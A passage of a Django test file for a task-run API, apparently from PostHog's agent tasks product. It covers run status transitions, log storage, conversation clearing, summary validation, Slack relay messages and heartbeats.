        self, _name, error_type_payload, expected_failure_error_type, mock_connect
    ):
        handle = mock_connect.return_value.get_workflow_handle.return_value
        handle.signal = AsyncMock()
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)

        response = self.client.patch(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/",
            {"status": "failed", "error_message": "Something went wrong", "error_type": "bogus"},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)

        response = self.client.patch(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/",
            {"status": "failed", "error_message": "Something went wrong", **error_type_payload},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        handle.signal.assert_awaited_once()
        self.assertEqual(handle.signal.call_args.args[0].__name__, "complete_task")
        self.assertEqual(handle.signal.call_args.kwargs["args"], ["failed", "Something went wrong"])

        run.refresh_from_db()
        self.assertEqual(run.status, TaskRun.Status.FAILED)
        self.assertEqual(run.error_message, "Something went wrong")
        self.assertEqual(run.state.get("failure_error_type"), expected_failure_error_type)

    @patch("products.tasks.backend.facade.api.signal_workflow_completion")
    def test_update_run_status_to_cancelled_signals_workflow(self, mock_signal):
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)

        response = self.client.patch(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/",
            {"status": "cancelled"},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        mock_signal.assert_called_once()
        call_args = mock_signal.call_args
        self.assertEqual(call_args[0][1], "cancelled")

    @patch("products.tasks.backend.facade.api.signal_workflow_completion")
    @patch("products.tasks.backend.push_dispatcher.notify_task_run_cancelled")
    def test_update_run_status_to_cancelled_triggers_push(self, mock_notify, _mock_signal):
        """Cancellation only flows through the API PATCH path — mark_completed / mark_failed
        cover the other terminal transitions. A regression that removes this hook would go
        undetected without an integration test here."""
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)

        response = self.client.patch(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/",
            {"status": "cancelled"},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        mock_notify.assert_called_once()
        self.assertEqual(str(mock_notify.call_args.args[0].id), str(run.id))

    @patch("products.tasks.backend.facade.api.signal_workflow_completion")
    @patch("products.tasks.backend.push_dispatcher.notify_task_run_cancelled")
    def test_update_run_status_to_non_cancelled_terminal_does_not_trigger_cancel_push(self, mock_notify, _mock_signal):
        """Sanity check: a PATCH to completed/failed must NOT fire the cancelled push."""
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)

        response = self.client.patch(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/",
            {"status": "completed"},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        mock_notify.assert_not_called()

    @patch("products.tasks.backend.facade.api.signal_workflow_completion")
    def test_update_run_non_terminal_status_does_not_signal(self, mock_signal):
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.QUEUED)

        response = self.client.patch(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/",
            {"status": "in_progress"},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        mock_signal.assert_not_called()

    @patch("products.tasks.backend.facade.api.signal_workflow_completion")
    def test_update_run_same_terminal_status_does_not_signal(self, mock_signal):
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.COMPLETED)

        response = self.client.patch(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/",
            {"status": "completed"},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        mock_signal.assert_not_called()

    def test_list_runs_for_task(self):
        task = self.create_task()

        run1 = TaskRun.objects.create(
            task=task,
            team=self.team,
            status=TaskRun.Status.QUEUED,
        )

        run2 = TaskRun.objects.create(
            task=task,
            team=self.team,
            status=TaskRun.Status.COMPLETED,
        )

        response = self.client.get(f"/api/projects/@current/tasks/{task.id}/runs/")
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        data = response.json()
        self.assertEqual(len(data["results"]), 2)
        run_ids = [r["id"] for r in data["results"]]
        self.assertIn(str(run1.id), run_ids)
        self.assertIn(str(run2.id), run_ids)

    def test_retrieve_specific_run(self):
        task = self.create_task()

        run = TaskRun.objects.create(
            task=task,
            team=self.team,
            status=TaskRun.Status.IN_PROGRESS,
        )

        # Add some logs to S3
        run.append_log([{"type": "info", "message": "Test log output"}])

        response = self.client.get(f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/")
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        data = response.json()
        self.assertEqual(data["id"], str(run.id))
        self.assertEqual(data["status"], "in_progress")
        # Verify log_url is returned (S3 presigned URL)
        self.assertIn("log_url", data)
        self.assertIsNotNone(data["log_url"])
        self.assertTrue(data["log_url"].startswith("http"))

    def test_retrieve_run_serves_the_sandbox_its_attribution_stamps(self):
        # The in-sandbox agent server reads run state back off this endpoint, so a stamp the
        # public filter drops never reaches the gateway. Sandbox credentials share that state.
        task = self.create_task()
        run = TaskRun.objects.create(
            task=task,
            team=self.team,
            status=TaskRun.Status.IN_PROGRESS,
            state={
                "ai_stage": "scout:custom",
                "ai_agent_name": "signals-scout-errors",
                "slack_app_agent_design_enabled": True,
                "sandbox_connect_token": "connect-token",
            },
        )

        response = self.client.get(f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/")

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        state = response.json()["state"]
        self.assertEqual(state["ai_stage"], "scout:custom")
        self.assertEqual(state["ai_agent_name"], "signals-scout-errors")
        self.assertTrue(state["slack_app_agent_design_enabled"])
        self.assertNotIn("sandbox_connect_token", state)

    def test_list_runs_only_returns_task_runs(self):
        task1 = self.create_task("Task 1")
        task2 = self.create_task("Task 2")

        run1 = TaskRun.objects.create(task=task1, team=self.team, status=TaskRun.Status.QUEUED)
        _run2 = TaskRun.objects.create(task=task2, team=self.team, status=TaskRun.Status.QUEUED)

        response = self.client.get(f"/api/projects/@current/tasks/{task1.id}/runs/")
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        data = response.json()
        self.assertEqual(len(data["results"]), 1)
        self.assertEqual(data["results"][0]["id"], str(run1.id))

    def test_retrieve_run_from_different_task_fails(self):
        task1 = self.create_task("Task 1")
        task2 = self.create_task("Task 2")

        run2 = TaskRun.objects.create(task=task2, team=self.team, status=TaskRun.Status.QUEUED)

        response = self.client.get(f"/api/projects/@current/tasks/{task1.id}/runs/{run2.id}/")
        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)

    def test_append_log_entries(self):
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/append_log/",
            {
                "entries": [
                    {"type": "info", "message": "Starting task"},
                    {"type": "progress", "message": "Step 1 complete"},
                ]
            },
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        run.refresh_from_db()

        # Verify logs are stored in S3
        assert run.log_url is not None
        log_content = object_storage.read(run.log_url)
        assert log_content is not None

        # Parse newline-delimited JSON
        log_entries = [json.loads(line) for line in log_content.strip().split("\n")]
        self.assertEqual(len(log_entries), 2)
        self.assertEqual(log_entries[0]["type"], "info")
        self.assertEqual(log_entries[0]["message"], "Starting task")
        self.assertEqual(log_entries[1]["type"], "progress")
        self.assertEqual(log_entries[1]["message"], "Step 1 complete")

    @parameterized.expand([("the_run_sandbox", True, 1), ("a_user", False, 0)])
    def test_append_log_captures_memory_reads_only_from(self, _name, from_sandbox, expected_events):
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)
        client = self._sandbox_oauth_client(task.id) if from_sandbox else self.client
        entry = {
            "type": "notification",
            "notification": {
                "method": "_posthog/memory_read",
                "params": {"slug": "-tmp-workspace", "file": "notes.md", "tool": "Read", "toolCallId": "toolu_1"},
            },
        }

        with patch("products.tasks.backend.models.posthoganalytics.capture") as mock_capture:
            response = client.post(
                f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/append_log/", {"entries": [entry]}, format="json"
            )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        captured = [c for c in mock_capture.call_args_list if c.kwargs.get("event") == "agent_memory_read"]
        self.assertEqual(len(captured), expected_events)

    def test_clear_conversation_records_the_boundary(self):
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.COMPLETED)

        response = self.client.post(f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/clear_conversation/")
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        log_content = object_storage.read(run.log_url)
        assert log_content is not None
        entries = [json.loads(line)["notification"] for line in log_content.strip().split("\n")]

        # The typed message first, so rehydration drops it with the rest of the pre-clear side.
        self.assertEqual(entries[0]["method"], "session/update")
        self.assertEqual(entries[0]["params"]["update"]["content"]["text"], "/clear")
        # The desktop client renders user turns from session/prompt requests and drops raw
        # user_message_chunks; this tag tells its log replay to promote the chunk into one.
        self.assertEqual(entries[0]["params"]["update"]["_meta"], {"importedUserPrompt": True})
        self.assertEqual(entries[1]["method"], "_posthog/conversation_cleared")
        # No agent session stands behind this marker, and resume reads sessionId to pick the
        # session it continues — carrying one would resume the conversation just cleared.
        self.assertNotIn("sessionId", entries[1]["params"])

        # A repeat clear with nothing recorded since must not stack another boundary.
        response = self.client.post(f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/clear_conversation/")
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        log_content = object_storage.read(run.log_url)
        assert log_content is not None
        self.assertEqual(len(log_content.strip().split("\n")), 2)

    @parameterized.expand([("queued", TaskRun.Status.QUEUED), ("in_progress", TaskRun.Status.IN_PROGRESS)])
    def test_clear_conversation_rejects_an_active_run(self, _name, run_status):
        # An active run's agent owns the clear, and its log has a live writer this
        # read-modify-write append would race.
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=run_status)

        response = self.client.post(f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/clear_conversation/")

        self.assertEqual(response.status_code, status.HTTP_409_CONFLICT)
        self.assertIsNone(object_storage.read(run.log_url, missing_ok=True))

    @patch("products.tasks.backend.temporal.process_task.activities.post_slack_update.post_slack_update")
    def test_set_output_with_pr_url_posts_slack_update_when_mapping_exists(self, mock_post_slack_update):
        from posthog.models.integration import Integration

        from products.slack_app.backend.models import SlackThreadTaskMapping

        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)
        integration = Integration.objects.create(team=self.team, kind="slack", integration_id="T_SLACK", config={})

        SlackThreadTaskMapping.objects.create(
            team=self.team,
            integration=integration,
            slack_workspace_id="T_SLACK",
            channel="C123",
            thread_ts="1234.5678",
            task=task,
            task_run=run,
            mentioning_slack_user_id="U123",
        )

        response = self.client.patch(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/set_output/",
            {"output": {"pr_url": "https://github.com/org/repo/pull/1"}},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        mock_post_slack_update.assert_called_once()
        input_arg = mock_post_slack_update.call_args[0][0]
        self.assertEqual(input_arg.run_id, str(run.id))
        self.assertEqual(input_arg.slack_thread_context["integration_id"], integration.pk)
        self.assertEqual(input_arg.slack_thread_context["channel"], "C123")
        self.assertEqual(input_arg.slack_thread_context["thread_ts"], "1234.5678")

    @parameterized.expand(
        [
            ("over_the_cap", {"summary": "x" * (tasks_facade.TASK_RUN_SUMMARY_MAX_CHARS + 1)}),
            ("not_a_string", {"summary": {"state": "halfway"}}),
            ("tag_not_a_slug", {"summary": "Reading", "tags": ["Feature Flags"]}),
            ("tag_with_padding", {"summary": "Reading", "tags": [" bug-fix "]}),
            ("tag_with_trailing_newline", {"summary": "Reading", "tags": ["bug-fix\n"]}),
            ("tag_over_the_cap", {"summary": "Reading", "tags": ["x" * (tasks_facade.TASK_RUN_TAG_MAX_CHARS + 1)]}),
            (
                "too_many_tags",
                {"summary": "Reading", "tags": [f"tag-{i}" for i in range(tasks_facade.TASK_RUN_TAGS_MAX_COUNT + 1)]},
            ),
        ]
    )
    def test_set_summary_rejects_an_unusable_summary(self, _name, payload):
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)

        response = self.client.patch(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/set_summary/",
            payload,
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        run.refresh_from_db()
        self.assertIsNone(run.task_summary)
        self.assertEqual(run.task_tags, [])

    @patch("products.tasks.backend.facade.api.signal_workflow_completion")
    def test_task_summary_does_not_collide_with_structured_summary_output(self, mock_signal_workflow_completion):
        task = self.create_task()
        task.json_schema = {
            "type": "object",
            "properties": {"summary": {"type": "string"}},
            "required": ["summary"],
            "additionalProperties": False,
        }
        task.save(update_fields=["json_schema"])
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)

        summary_response = self.client.patch(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/set_summary/",
            {"summary": "Reading the schema"},
            format="json",
        )

        self.assertEqual(summary_response.status_code, status.HTTP_200_OK)
        mock_signal_workflow_completion.assert_not_called()
        run.refresh_from_db()
        self.assertFalse(run.output)

        output_response = self.client.patch(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/set_output/",
            {"output": {"summary": "Final result"}},
            format="json",
        )

        self.assertEqual(output_response.status_code, status.HTTP_200_OK)
        mock_signal_workflow_completion.assert_called_once()
        run.refresh_from_db()
        self.assertEqual(run.output, {"summary": "Final result"})

    @parameterized.expand(
        [
            ("agent_owned_run", {}, 1),
            ("caller_ended_run", {"caller_ends_run": True}, 0),
        ]
    )
    @patch("products.tasks.backend.facade.api.signal_workflow_completion")
    def test_set_output_completes_a_schema_run_unless_the_caller_ends_it(
        self, _name, run_state, expected_signals, mock_signal_workflow_completion
    ):
        task = self.create_task()
        task.json_schema = {
            "type": "object",
            "properties": {"summary": {"type": "string"}},
            "required": ["summary"],
            "additionalProperties": False,
        }
        task.save(update_fields=["json_schema"])
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS, state=run_state)

        response = self.client.patch(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/set_output/",
            {"output": {"summary": "Final result"}},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(mock_signal_workflow_completion.call_count, expected_signals)
        run.refresh_from_db()
        self.assertEqual(run.output, {"summary": "Final result"})

        runtime_client = self._sandbox_oauth_client(task.id, scopes="task:read internal_run:read internal_run:write")
        mock_signal_workflow_completion.reset_mock()
        response = runtime_client.patch(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/set_output/",
            {"output": {"summary": "Assessed result"}},
            format="json",
        )
        assert response.status_code == status.HTTP_200_OK, response.json()
        assert mock_signal_workflow_completion.call_count == expected_signals
        run.refresh_from_db()
        assert run.output == {"summary": "Assessed result"}
        response = runtime_client.patch(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/set_output/",
            {"output": {"unvalidated": True}},
            format="json",
        )
        assert response.status_code == status.HTTP_400_BAD_REQUEST
        run.refresh_from_db()
        assert run.output == {"summary": "Assessed result"}

    @patch("products.tasks.backend.models.TaskRun.publish_stream_state_event")
    def test_set_output_publishes_stream_state_event(self, mock_publish_stream_state_event):
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)

        response = self.client.patch(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/set_output/",
            {"output": {"pr_url": "https://github.com/org/repo/pull/1"}},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        mock_publish_stream_state_event.assert_called_once()

    @patch("products.tasks.backend.temporal.process_task.activities.post_slack_update.post_slack_update")
    def test_partial_update_with_pr_url_posts_slack_update_when_mapping_exists(self, mock_post_slack_update):
        from posthog.models.integration import Integration

        from products.slack_app.backend.models import SlackThreadTaskMapping

        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)
        integration = Integration.objects.create(team=self.team, kind="slack", integration_id="T_SLACK", config={})

        SlackThreadTaskMapping.objects.create(
            team=self.team,
            integration=integration,
            slack_workspace_id="T_SLACK",
            channel="C123",
            thread_ts="1234.5678",
            task=task,
            task_run=run,
            mentioning_slack_user_id="U123",
        )

        response = self.client.patch(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/",
            {"output": {"pr_url": "https://github.com/org/repo/pull/2"}, "status": "in_progress"},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        mock_post_slack_update.assert_called_once()
        input_arg = mock_post_slack_update.call_args[0][0]
        self.assertEqual(input_arg.run_id, str(run.id))
        self.assertEqual(input_arg.slack_thread_context["integration_id"], integration.pk)

    def test_partial_update_merges_output_dict(self):
        task = self.create_task()
        run = TaskRun.objects.create(
            task=task,
            team=self.team,
            status=TaskRun.Status.IN_PROGRESS,
            output={"head_branch": "posthog-code/update-readme"},
        )

        response = self.client.patch(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/",
            {"output": {"pr_url": "https://github.com/org/repo/pull/2"}},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        run.refresh_from_db()
        assert isinstance(run.output, dict)
        self.assertEqual(
            run.output,
            {
                "head_branch": "posthog-code/update-readme",
                "pr_url": "https://github.com/org/repo/pull/2",
                "pr_urls": ["https://github.com/org/repo/pull/2"],
            },
        )

        response = self.client.patch(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/",
            {
                "output": {
                    "pr_url": "https://github.com/org/repo/pull/2",
                    "pr_urls": [
                        "https://github.com/org/repo/pull/2",
                        "https://github.com/org/other/pull/3",
                    ],
                }
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        run.refresh_from_db()
        self.assertEqual(
            run.output["pr_urls"],
            ["https://github.com/org/repo/pull/2", "https://github.com/org/other/pull/3"],
        )

    def test_partial_update_does_not_restore_stale_state(self):
        task = self.create_task()
        run = TaskRun.objects.create(
            task=task,
            team=self.team,
            status=TaskRun.Status.IN_PROGRESS,
            state={
                "mode": "interactive",
                "pending_user_message": "read the attachment",
                "pending_user_artifact_ids": ["artifact-123"],
            },
        )
        stale_run = TaskRun.objects.get(id=run.id)

        TaskRun.update_state_atomic(
            run.id,
            updates={"sandbox_id": "sandbox-123"},
            remove_keys=["pending_user_message", "pending_user_artifact_ids"],
        )

        with patch("products.tasks.backend.presentation.views.api.TaskRunViewSet.get_object", return_value=stale_run):
            response = self.client.patch(
                f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/",
                {"stage": "executing"},
                format="json",
            )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        run.refresh_from_db()
        self.assertEqual(run.stage, "executing")
        self.assertEqual(run.state["mode"], "interactive")
        self.assertEqual(run.state["sandbox_id"], "sandbox-123")
        self.assertNotIn("pending_user_message", run.state)
        self.assertNotIn("pending_user_artifact_ids", run.state)

    def test_partial_update_state_remove_keys_is_atomic(self):
        task = self.create_task()
        run = TaskRun.objects.create(
            task=task,
            team=self.team,
            status=TaskRun.Status.IN_PROGRESS,
            state={
                "mode": "interactive",
                "pending_user_message": "read the attachment",
                "pending_user_artifact_ids": ["artifact-123"],
            },
        )
        stale_run = TaskRun.objects.get(id=run.id)

        TaskRun.update_state_atomic(
            run.id,
            updates={"sandbox_id": "sandbox-123"},
        )

        with patch("products.tasks.backend.presentation.views.api.TaskRunViewSet.get_object", return_value=stale_run):
            response = self.client.patch(
                f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/",
                {"state_remove_keys": ["pending_user_message", "pending_user_artifact_ids"]},
                format="json",
            )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        run.refresh_from_db()
        self.assertEqual(run.state["mode"], "interactive")
        self.assertEqual(run.state["sandbox_id"], "sandbox-123")
        self.assertNotIn("pending_user_message", run.state)
        self.assertNotIn("pending_user_artifact_ids", run.state)

    @parameterized.expand(
        [
            ("without_a_trace_id", {}, None),
            (
                "with_a_trace_id",
                {"trace_id": "f960aead-b2af-4ee0-b0eb-630109a1b2a0"},
                "f960aead-b2af-4ee0-b0eb-630109a1b2a0",
            ),
        ]
    )
    @patch("products.tasks.backend.temporal.client.execute_posthog_code_agent_relay_workflow")
    def test_relay_message_enqueues_slack_relay_workflow(
        self, _name, extra_body, expected_trace_id, mock_execute_relay
    ):
        from posthog.models.integration import Integration

        from products.slack_app.backend.models import SlackThreadTaskMapping

        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)
        mock_execute_relay.return_value = "relay-1"

        integration = Integration.objects.create(team=self.team, kind="slack", integration_id="T_SLACK", config={})
        SlackThreadTaskMapping.objects.create(
            team=self.team,
            integration=integration,
            slack_workspace_id="T_SLACK",
            channel="C123",
            thread_ts="1234.5678",
            task=task,
            task_run=run,
            mentioning_slack_user_id="U123",
        )
        mock_execute_relay.return_value = "relay-1"

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/relay_message/",
            {"text": "Which license should I use?", **extra_body},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(response.json(), {"status": "accepted", "relay_id": "relay-1"})
        mock_execute_relay.assert_called_once_with(
            run_id=str(run.id),
            text="Which license should I use?",
            delete_progress=True,
            message_id=None,
            trace_id=expected_trace_id,
            offer_reply_suggestions=True,
            offer_feature_tip=True,
        )

    @parameterized.expand(
        [
            (
                "prefers_last_non_empty_text_part",
                {
                    "text": "I'll pull DAU.\n\nHere's your answer.",
                    "text_parts": ["I'll pull DAU.", "Here's your answer."],
                },
                "Here's your answer.",
            ),
            (
                "falls_back_to_text_when_parts_only_blank",
                {"text": "actual message", "text_parts": ["", "   "]},
                "actual message",
            ),
        ]
    )
    @patch("products.tasks.backend.temporal.client.execute_posthog_code_agent_relay_workflow")
    def test_relay_message_text_selection(self, _name, payload, expected_posted_text, mock_execute_relay):
        from posthog.models.integration import Integration

        from products.slack_app.backend.models import SlackThreadTaskMapping

        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)
        mock_execute_relay.return_value = "relay-selected"

        integration = Integration.objects.create(team=self.team, kind="slack", integration_id="T_SLACK", config={})
        SlackThreadTaskMapping.objects.create(
            team=self.team,
            integration=integration,
            slack_workspace_id="T_SLACK",
            channel="C123",
            thread_ts="1234.5678",
            task=task,
            task_run=run,
            mentioning_slack_user_id="U123",
        )

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/relay_message/",
            payload,
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        mock_execute_relay.assert_called_once_with(
            run_id=str(run.id),
            text=expected_posted_text,
            delete_progress=True,
            message_id=None,
            trace_id=None,
            offer_reply_suggestions=True,
            offer_feature_tip=True,
        )

    @patch("products.tasks.backend.temporal.client.execute_posthog_code_agent_relay_workflow")
    def test_relay_message_skips_when_no_slack_mapping(self, mock_execute_relay):
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/relay_message/",
            {"text": "Which license should I use?"},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(response.json(), {"status": "skipped"})
        mock_execute_relay.assert_not_called()

    @patch("products.tasks.backend.temporal.client.execute_posthog_code_agent_relay_workflow")
    def test_relay_message_skips_for_terminal_run(self, mock_execute_relay):
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.COMPLETED)

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/relay_message/",
            {"text": "Done"},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(response.json(), {"status": "skipped"})
        mock_execute_relay.assert_not_called()

    @patch("products.tasks.backend.temporal.client.execute_posthog_code_agent_relay_workflow")
    def test_relay_message_rejects_blank_text(self, mock_execute_relay):
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/relay_message/",
            {"text": "   "},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        mock_execute_relay.assert_not_called()

    @patch(
        "products.tasks.backend.temporal.client.execute_posthog_code_agent_relay_workflow",
        side_effect=Exception("temporal down"),
    )
    def test_relay_message_returns_503_on_enqueue_failure(self, mock_execute_relay):
        from posthog.models.integration import Integration

        from products.slack_app.backend.models import SlackThreadTaskMapping

        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)

        integration = Integration.objects.create(team=self.team, kind="slack", integration_id="T_SLACK", config={})
        SlackThreadTaskMapping.objects.create(
            team=self.team,
            integration=integration,
            slack_workspace_id="T_SLACK",
            channel="C123",
            thread_ts="1234.5678",
            task=task,
            task_run=run,
            mentioning_slack_user_id="U123",
        )

        SlackThreadTaskMapping.objects.create(
            team=self.team,
            integration=integration,
            slack_workspace_id="T_SLACK",
            channel="C456",
            thread_ts="5678.1234",
            task=task,
            task_run=run,
            mentioning_slack_user_id="U456",
        )

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/relay_message/",
            {"text": "hello"},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_503_SERVICE_UNAVAILABLE)
        self.assertIn("error", response.json())

    def test_append_log_to_existing_entries(self):
        task = self.create_task()
        run = TaskRun.objects.create(
            task=task,
            team=self.team,
            status=TaskRun.Status.IN_PROGRESS,
        )

        # Add first batch
        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/append_log/",
            {"entries": [{"type": "info", "message": "Initial entry"}]},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        # Add second batch
        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/append_log/",
            {"entries": [{"type": "success", "message": "Task completed"}]},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        run.refresh_from_db()

        # All logs should be stored in S3
        assert run.log_url is not None
        log_content = object_storage.read(run.log_url)
        assert log_content is not None

        # Parse newline-delimited JSON
        log_entries = [json.loads(line) for line in log_content.strip().split("\n")]
        self.assertEqual(len(log_entries), 2)
        self.assertEqual(log_entries[0]["message"], "Initial entry")
        self.assertEqual(log_entries[1]["message"], "Task completed")

    @parameterized.expand(
        [
            ("live_local_run", TaskRun.Environment.LOCAL, TaskRun.Status.QUEUED, 204, TaskRun.Status.QUEUED),
            (
                "completed_local_run_reopens",
                TaskRun.Environment.LOCAL,
                TaskRun.Status.COMPLETED,
                204,
                TaskRun.Status.QUEUED,
            ),
            ("failed_local_run", TaskRun.Environment.LOCAL, TaskRun.Status.FAILED, 409, TaskRun.Status.FAILED),
            ("cancelled_local_run", TaskRun.Environment.LOCAL, TaskRun.Status.CANCELLED, 409, TaskRun.Status.CANCELLED),
            ("cloud_run", TaskRun.Environment.CLOUD, TaskRun.Status.IN_PROGRESS, 409, TaskRun.Status.IN_PROGRESS),
        ]
    )
    def test_heartbeat_keeps_a_local_run_alive(self, _name, environment, run_status, expected_response, status_after):
        task = self.create_task()
        run = TaskRun.objects.create(
            task=task,
            team=self.team,
            status=run_status,
            environment=environment,
            completed_at=django_timezone.now() if run_status == TaskRun.Status.COMPLETED else None,
        )

        response = self.client.post(f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/heartbeat/")

        self.assertEqual(response.status_code, expected_response)
        run.refresh_from_db()
        self.assertEqual(run.status, status_after)
        self.assertEqual(run.last_heartbeat_at is not None, expected_response == 204)
        self.assertIsNone(run.agent_status)
        if run.status == TaskRun.Status.QUEUED:
            self.assertIsNone(run.completed_at)

    @parameterized.expand(
        [
            ("completed_run_is_not_reopened", TaskRun.Status.COMPLETED),
            ("live_run_takes_no_heartbeat", TaskRun.Status.QUEUED),
        ]
    )
    def test_heartbeat_is_refused_for_a_run_of_a_finished_task(self, _name, run_status):
        task = self.create_task()
        Task.objects.filter(id=task.id).update(status=Task.Status.DONE, profile="user")
        run = TaskRun.objects.create(
            task=task, team=self.team, status=run_status, environment=TaskRun.Environment.LOCAL
        )

        response = self.client.post(f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/heartbeat/")

        self.assertEqual(response.status_code, status.HTTP_409_CONFLICT)
        run.refresh_from_db()
        self.assertEqual(run.status, run_status)
        self.assertIsNone(run.last_heartbeat_at)

    def test_append_log_empty_entries_fails(self):
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/append_log/",
            {"entries": []},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)

    @patch("products.tasks.backend.models.TaskRun.heartbeat_workflow")
    def test_append_log_calls_heartbeat_workflow(self, mock_heartbeat):
